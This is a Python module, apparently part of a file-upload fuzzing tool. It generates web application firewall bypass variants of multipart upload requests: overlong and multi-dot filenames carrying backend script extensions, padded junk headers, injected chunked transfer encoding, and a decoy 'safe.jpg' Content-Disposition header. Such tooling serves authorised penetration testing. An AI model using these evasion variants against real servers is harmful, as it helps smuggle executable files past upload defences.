# -*- coding: utf-8 -*-
"""WAF 绕过策略"""

from .base import FuzzStrategy
from ..utils.helpers import extract_filename_parts
from ..utils.constants import BACKEND_LANGUAGES


class WAFBypassStrategy(FuzzStrategy):
    name = "waf_bypass"
    description = "WAF bypass techniques"
    category = "waf_bypass"

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        for lang in self.config.target_languages:
            ext = BACKEND_LANGUAGES[lang][0]

            long_name = 'A' * 200 + '.{}'.format(ext)
            yield self._replace_filename(template, filename_match, long_name)

            dotted_name = '{}.....{}'.format(base_name, ext)
            yield self._replace_filename(template, filename_match, dotted_name)

            if 'Content-Disposition:' in template:
                junk_header = 'X-Junk: ' + 'A' * 500 + '\r\n'
                modified = template.replace('Content-Disposition:',
                                           junk_header + 'Content-Disposition:')
                modified = self._replace_filename(modified, filename_match,
                                                 '{}.{}'.format(base_name, ext))
                yield modified

            if 'Content-Type:' in template:
                chunked = template.replace('Content-Type:',
                                          'Transfer-Encoding: chunked\r\nContent-Type:')
                chunked = self._replace_filename(chunked, filename_match,
                                                '{}.{}'.format(base_name, ext))
                yield chunked

            if 'Content-Disposition:' in template:
                double_cd = template.replace(
                    'Content-Disposition:',
                    'Content-Disposition: form-data; name="decoy"; filename="safe.jpg"\r\nContent-Disposition:'
                )
                double_cd = self._replace_filename(double_cd, filename_match,
                                                  '{}.{}'.format(base_name, ext))
                yield double_cd
